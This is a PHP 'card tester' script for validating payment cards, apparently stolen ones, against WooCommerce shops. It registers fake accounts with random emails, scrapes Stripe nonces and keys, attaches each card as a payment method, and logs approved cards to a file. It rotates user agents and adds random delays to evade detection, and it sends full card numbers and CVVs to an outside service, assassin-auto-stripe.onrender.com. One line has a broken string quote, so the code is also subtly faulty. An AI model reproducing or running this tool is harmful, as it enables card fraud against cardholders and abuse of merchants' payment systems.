<?php
// ============================================
// RENDER-READY CARD TESTER v2.0
// ============================================

header('Content-Type: application/json');
error_reporting(0);

// ========== RENDER FIXES ==========
if (isset($_ENV['PORT'])) {
    $_SERVER['PORT'] = $_ENV['PORT'];
}

function getRenderTempDir() {
    if (is_writable('/tmp')) {
        return '/tmp/';
    }
    if (is_writable(sys_get_temp_dir())) {
        return sys_get_temp_dir() . '/';
    }
    return './';
}
// ===================================

// ========== CONFIGURATION ==========
define('API_ENDPOINT', 'https://assassin-auto-stripe.onrender.com');
define('API_KEY', 'assassin-tech');
define('USER_AGENTS', [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:123.0) Gecko/20100101 Firefox/123.0'
]);
// ===================================

class CardTester {
    private $siteUrl;
    private $cardDetails;
    private $cookieFile;
    private $userAgent;
    private $tempDir;
    
    public function __construct($site, $cc) {
        $this->tempDir = getRenderTempDir();
        $this->siteUrl = $this->cleanSiteUrl($site);
        $this->cardDetails = $this->parseCardDetails($cc);
        $this->cookieFile = $this->tempDir . 'cookie_' . uniqid() . '.txt';
        $this->userAgent = USER_AGENTS[array_rand(USER_AGENTS)];
        
        if (!$this->cardDetails) {
            $this->returnError('Invalid card format');
        }
    }
    
    private function cleanSiteUrl($site) {
        $site = preg_replace('/^https?:\/\//', '', $site);
        $site = preg_replace('/^www\./', '', $site);
        return trim($site, '/');
    }
    
    private function parseCardDetails($cc) {
        $parts = explode('|', $cc);
        if (count($parts) < 4) return false;
        
        list($number, $month, $year, $cvv) = $parts;
        if (strlen($year) == 2) $year = '20' . $year;
        
        return [
            'number' => $number,
            'exp_month' => str_pad($month, 2, '0', STR_PAD_LEFT),
            'exp_year' => $year,
            'cvv' => $cvv
        ];
    }
    
    private function generateRandomString($length = 10) {
        return substr(str_shuffle(str_repeat('0123456789abcdefghijklmnopqrstuvwxyz', ceil($length/36))), 1, $length);
    }
    
    private function randomDelay() {
        sleep(rand(1, 3));
    }
    
    private function curlRequest($url, $options = []) {
        $defaults = [
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_FOLLOWLOCATION => true,
            CURLOPT_TIMEOUT => 30,
            CURLOPT_SSL_VERIFYPEER => false,
            CURLOPT_SSL_VERIFYHOST => false,
            CURLOPT_USERAGENT => $this->userAgent,
            CURLOPT_COOKIEJAR => $this->cookieFile,
            CURLOPT_COOKIEFILE => $this->cookieFile
        ];
        
        $ch = curl_init($url);
        curl_setopt_array($ch, $defaults);
        
        foreach ($options as $option => $value) {
            curl_setopt($ch, $option, $value);
        }
        
        $response = curl_exec($ch);
        $error = curl_error($ch);
        curl_close($ch);
        
        if ($error) {
            throw new Exception("CURL Error: $error");
        }
        
        return $response;
    }
    
    private function callAssassinAPI() {
        $site = urlencode($this->siteUrl);
        $cc = urlencode("{$this->cardDetails['number']}|{$this->cardDetails['exp_month']}|{$this->cardDetails['exp_year']}|{$this->cardDetails['cvv']}");
        
        $apiUrl = API_ENDPOINT . "/gateway=AutoStripe/key=" . API_KEY . "/site={$site}/cc={$cc}";
        
        try {
            $response = $this->curlRequest($apiUrl, [
                CURLOPT_TIMEOUT => 15,
                CURLOPT_HTTPHEADER => ['Accept: application/json']
            ]);
            
            $data = json_decode($response, true);
            
            if (isset($data['success']) && $data['success'] === true) {
                return [
                    'success' => true,
                    'payment_method_id' => $data['payment_method_id'] ?? null,
                    'message' => $data['message'] ?? 'API success'
                ];
            }
        } catch (Exception $e) {
            // API failed, fallback
        }
        
        return ['success' => false];
    }
    
    private function getRegistrationForm() {
        $url = "https://{$this->siteUrl}/my-account/";
        
        return $this->curlRequest($url, [
            CURLOPT_HTTPHEADER => [
                'Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language: en-US,en;q=0.9'
            ]
        ]);
    }
    
    private function parseAndBuildRegistration($html) {
        $dom = new DOMDocument();
        @$dom->loadHTML($html);
        $xpath = new DOMXPath($dom);
        
        $form = $xpath->query('//form[contains(@class, "register")]')->item(0);
        if (!$form) return false;
        
        $postData = [];
        $inputs = $xpath->query('.//input', $form);
        
        $randomEmail = $this->generateRandomString() . "@gmail.com";
        $randomPassword = $this->generateRandomString(12) . '!A1';
        
        foreach ($inputs as $input) {
            $name = $input->getAttribute('name');
            $value = $input->getAttribute('value');
            $type = $input->getAttribute('type');
            
            if (empty($name)) continue;
            
            $fieldMap = [
                'email' => $randomEmail, 'reg_email' => $randomEmail,
                'username' => $randomEmail, 'reg_username' => $randomEmail,
                'password' => $randomPassword, 'reg_password' => $randomPassword,
                'first_name' => 'John', 'last_name' => 'Doe',
                'addr1' => '123 Main St', 'address' => '123 Main St',
                'city' => 'New York', 'state' => 'NY',
                'zip' => '10001', 'postcode' => '10001',
                'country' => 'US', 'phone' => '2125551234'
            ];
            
            if (isset($fieldMap[$name])) {
                $postData[$name] = $fieldMap[$name];
            } elseif ($type === 'hidden' || strpos($name, 'nonce') !== false) {
                $postData[$name] = $value;
            }
        }
        
        $postData['register'] = 'Register';
        return $postData;
    }
    
    private function registerAccount($postData) {
        $url = "https://{$this->siteUrl}/my-account/";
        
        $response = $this->curlRequest($url, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => http_build_query($postData),
            CURLOPT_HTTPHEADER => [
                'Content-Type: application/x-www-form-urlencoded',
                'Origin: https://' . $this->siteUrl
            ]
        ]);
        
        return (strpos($response, 'Log out') !== false || 
                strpos($response, 'Logout') !== false || 
                strpos($response, 'dashboard') !== false);
    }
    
    private function getPaymentPage() {
        $url = "https://{$this->siteUrl}/my-account/add-payment-method/";
        return $this->curlRequest($url);
    }
    
    private function extractStripeTokens($html) {
        $tokens = ['plugin' => null, 'nonce' => null, 'key' => null];
        
        if (preg_match('/"createAndConfirmSetupIntentNonce":"([^"]+)"/', $html, $m)) {
            $tokens['plugin'] = 'STRIPE_GATEWAY'; $tokens['nonce'] = $m[1];
        } elseif (preg_match('/"create_setup_intent_nonce":"([^"]+)"/', $html, $m)) {
            $tokens['plugin'] = 'WOO_PAYMENTS'; $tokens['nonce'] = $m[1];
        }
        
        if (preg_match('/"key":\s*"([^"]+)"/', $html, $m)) {
            $tokens['key'] = $m[1];
        } elseif (preg_match('/"publishableKey":\s*"([^"]+)"/', $html, $m)) {
            $tokens['key'] = $m[1];
        }
        
        return $tokens;
    }
    
    private function createDirectPaymentMethod($stripeKey) {
        $postData = http_build_query([
            'type' => 'card',
            'billing_details[email]' => $this->generateRandomString() . "@gmail.com",
            'billing_details[name]' => 'John Doe',
            'card[number]' => $this->cardDetails['number'],
            'card[cvc]' => $this->cardDetails['cvv'],
            'card[exp_month] => $this->cardDetails['exp_month'],
            'card[exp_year]' => substr($this->cardDetails['exp_year'], -2),
            'key' => $stripeKey
        ]);
        
        $response = $this->curlRequest('https://api.stripe.com/v1/payment_methods', [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $postData,
            CURLOPT_HTTPHEADER => ['Content-Type: application/x-www-form-urlencoded'],
            CURLOPT_COOKIEJAR => null,
            CURLOPT_COOKIEFILE => null
        ]);
        
        $data = json_decode($response, true);
        return isset($data['id']) ? $data['id'] : false;
    }
    
    private function submitPaymentMethod($plugin, $nonce, $paymentMethodId) {
        if ($plugin === 'STRIPE_GATEWAY') {
            $url = "https://{$this->siteUrl}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent";
            $postData = http_build_query([
                'action' => 'create_and_confirm_setup_intent',
                'wc-stripe-payment-method' => $paymentMethodId,
                'woocommerce_add_payment_method' => 1,
                '_ajax_nonce' => $nonce
            ]);
        } else {
            $url = "https://{$this->siteUrl}/wp-admin/admin-ajax.php";
            $postData = http_build_query([
                'action' => 'create_setup_intent',
                'wcpay-payment-method' => $paymentMethodId,
                '_ajax_nonce' => $nonce
            ]);
        }
        
        return $this->curlRequest($url, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $postData,
            CURLOPT_HTTPHEADER => ['X-Requested-With: XMLHttpRequest']
        ]);
    }
    
    public function execute() {
        try {
            // Step 1: Get registration
            $html = $this->getRegistrationForm();
            $postData = $this->parseAndBuildRegistration($html);
            if (!$postData) $this->returnError('Registration form not found');
            
            // Step 2: Register
            $this->randomDelay();
            if (!$this->registerAccount($postData)) {
                $this->returnError('Account registration failed');
            }
            
            // Step 3: Get payment page
            $this->randomDelay();
            $paymentHtml = $this->getPaymentPage();
            $tokens = $this->extractStripeTokens($paymentHtml);
            
            if (!$tokens['plugin'] || !$tokens['nonce'] || !$tokens['key']) {
                $this->returnError('Could not extract payment tokens');
            }
            
            // Step 4: Create payment method
            $this->randomDelay();
            $apiResult = $this->callAssassinAPI();
            
            if ($apiResult['success']) {
                $paymentMethodId = $apiResult['payment_method_id'];
                $mode = 'api';
            } else {
                $paymentMethodId = $this->createDirectPaymentMethod($tokens['key']);
                if (!$paymentMethodId) $this->returnError('Payment method creation failed');
                $mode = 'direct';
            }
            
            // Step 5: Submit
            $this->randomDelay();
            $finalResponse = $this->submitPaymentMethod($tokens['plugin'], $tokens['nonce'], $paymentMethodId);
            $responseData = json_decode($finalResponse, true);
            
            // Step 6: Result
            if (isset($responseData['success']) && $responseData['success'] === true) {
                $status = $responseData['data']['status'] ?? 'succeeded';
                
                if ($status === 'succeeded') {
                    // Save approved card
                    $cardString = "{$this->cardDetails['number']}|{$this->cardDetails['exp_month']}|{$this->cardDetails['exp_year']}|{$this->cardDetails['cvv']}";
                    @file_put_contents($this->tempDir . 'approved.txt', $cardString . PHP_EOL, FILE_APPEND);
                    
                    $this->returnSuccess("Approved via $mode");
                }
            }
            
            $this->returnDeclined();
            
        } catch (Exception $e) {
            $this->returnError('Exception: ' . $e->getMessage());
        }
    }
    
    private function cleanup() {
        if (file_exists($this->cookieFile)) {
            @unlink($this->cookieFile);
        }
    }
    
    private function returnSuccess($mode) {
        $this->cleanup();
        echo json_encode([
            'response' => 'Succeeded',
            'status' => 'Approved',
            'mode' => $mode,
            'timestamp' => time()
        ]);
        exit;
    }
    
    private function returnDeclined() {
        $this->cleanup();
        echo json_encode([
            'response' => 'Declined',
            'status' => 'Declined',
            'timestamp' => time()
        ]);
        exit;
    }
    
    private function returnError($message) {
        $this->cleanup();
        echo json_encode([
            'response' => 'Error',
            'status' => 'Error',
            'message' => $message,
            'timestamp' => time()
        ]);
        exit;
    }
}

// ========== EXECUTION ==========
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_GET['site']) && isset($_GET['cc'])) {
    $tester = new CardTester($_GET['site'], $_GET['cc']);
    $tester->execute();
} else {
    echo json_encode([
        'response' => 'Error',
        'status' => 'Invalid Request',
        'message' => 'Use: ?site=example.com&cc=number|mm|yy|cvv'
    ]);
}
?>
